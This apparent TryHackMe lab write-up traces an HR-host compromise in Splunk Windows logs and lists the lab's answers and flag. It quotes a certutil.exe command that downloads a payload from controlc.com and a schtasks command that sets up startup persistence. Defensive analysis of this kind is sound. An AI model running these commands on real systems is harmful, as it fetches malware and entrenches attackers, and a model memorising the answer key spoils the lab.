🛡️ Splunk Investigation: Host-Centric Suspicious Process Execution

**Analyst:** Abdalrahman Alfatih

**Date:** October 29, 2025

## 📝 Executive Summary

This investigation was initiated based on an Intrusion Detection System (IDS) alert indicating suspicious process execution on a host within the Human Resources (HR) department. Using Splunk to analyze Windows Event Logs (Event ID 4688), we successfully identified an **Imposter Account**, linked it to **Persistence** mechanisms (Scheduled Tasks), and tracked the execution of a **Living Off The Land Binary (LOLBIN)** used to download a malicious payload.

## 🔬 Investigation Details

The raw data was indexed in Splunk under `win_eventlogs`, focusing on process creation logs (`EventCode=4688`).

---

### Phase 1: Initial Triage and Scope

#### 1. How many logs are ingested from the month of March, 2022?

**Query Used (Conceptual):**
```splunk
index=win_eventlogs EventCode=4688 earliest="3/1/2022:0:0:0" latest="3/31/2022:23:59:59" | stats count
Metric	Answer
Log Count	13959

Export to Sheets

Phase 2: Identifying the Imposter Account and Persistence
2. Imposter Alert: There seems to be an imposter account observed in the logs, what is the name of that user?
Analysis: We queried for all unique usernames to find an account that did not match the official departmental naming convention (James, Moin, Katrina, Haroon, Chris, Diana, Bell, Amelia, Deepak).

Query Used (as suggested):

Code snippet

index=win_eventlogs EventCode=4688 | dedup user | table user
User Found	Status	Justification
Chris.fort	Imposter/Suspicious	An extension (.fort) was added to the legitimate Chris account, a common technique for threat actors to blend in.

Export to Sheets

Answer: Chris.fort

3. Which user from the HR department was observed to be running scheduled tasks?
Analysis: We investigated the activity of the Imposter Account (Chris.fort) and then focused on the common Windows binary schtasks.exe (Scheduled Tasks) to find evidence of establishing persistence.

Key Command Line Found:

/create /tn OfficUpdater /tr "C:\Users\Chris.fort\AppData\Local\Temp\update.exe" /sc onstart
Finding	Answer	Explanation
User Running Task	Chris.fort	The command line explicitly shows the execution path within the Chris.fort profile.
Security Implication	Persistence	Creating a task named OfficUpdater to run a file from a temporary directory (update.exe) at system start-up is a strong indicator of persistence.

Export to Sheets

Answer: Chris.fort

Phase 3: LOLBIN Execution and Payload Retrieval
4. Which user from the HR department executed a system process (LOLBIN) to download a payload from a file-sharing host.
Analysis: A systematic search was performed for common LOLBINs (like certutil.exe, bitsadmin.exe, powershell.exe) across the remaining legitimate HR users.

Query Used (Conceptual):

Code snippet

index=win_eventlogs user="Haroon" OR user="Chris" OR user="Diana" | search CommandLine=*certutil* OR CommandLine=*bitsadmin*
Finding	Answer	Justification
User Executing LOLBIN	Haroon	The certutil.exe execution was observed under this user's context.

Export to Sheets

Answer: Haroon

5. To bypass the security controls, which system process (lolbin) was used to download a payload from the internet?
Key Command Line Found:

certutil.exe -urlcache -f - [https://controlc.com/e4d11035](https://controlc.com/e4d11035) benign.exe
Answer: certutil.exe

6. What was the date that this binary was executed by the infected host? (YYYY-MM-DD)
Source:

EventTime: 2022-03-04T10:38:28Z
Answer: 2022-03-04

7. Which third-party site was accessed to download the malicious payload?
Source:

CommandLine: certutil.exe -urlcache -f - [https://controlc.com/e4d11035](https://controlc.com/e4d11035) benign.exe
Answer: controlc.com

8. What is the name of the file that was saved on the host machine from the C2 server during the post-exploitation phase?
Source:

CommandLine: certutil.exe -urlcache -f - [https://controlc.com/e4d11035](https://controlc.com/e4d11035) benign.exe
Answer: benign.exe

9. The suspicious file downloaded from the C2 server contained malicious content with the pattern THM{..........}; what is that pattern?
Analysis: The URL from the command line (https://controlc.com/e4d11035) was accessed to retrieve the actual content/flag.

Answer: THM{KJ&*H^B0}

🎉 Conclusion
The investigation successfully mapped the attack chain: An initial compromise led to the creation of the Chris.fort imposter account for persistence. Further post-exploitation activity, involving the use of the certutil.exe LOLBIN to download a malicious payload from controlc.com, was executed under the legitimate Haroon account, indicating potential credential compromise or session hijacking.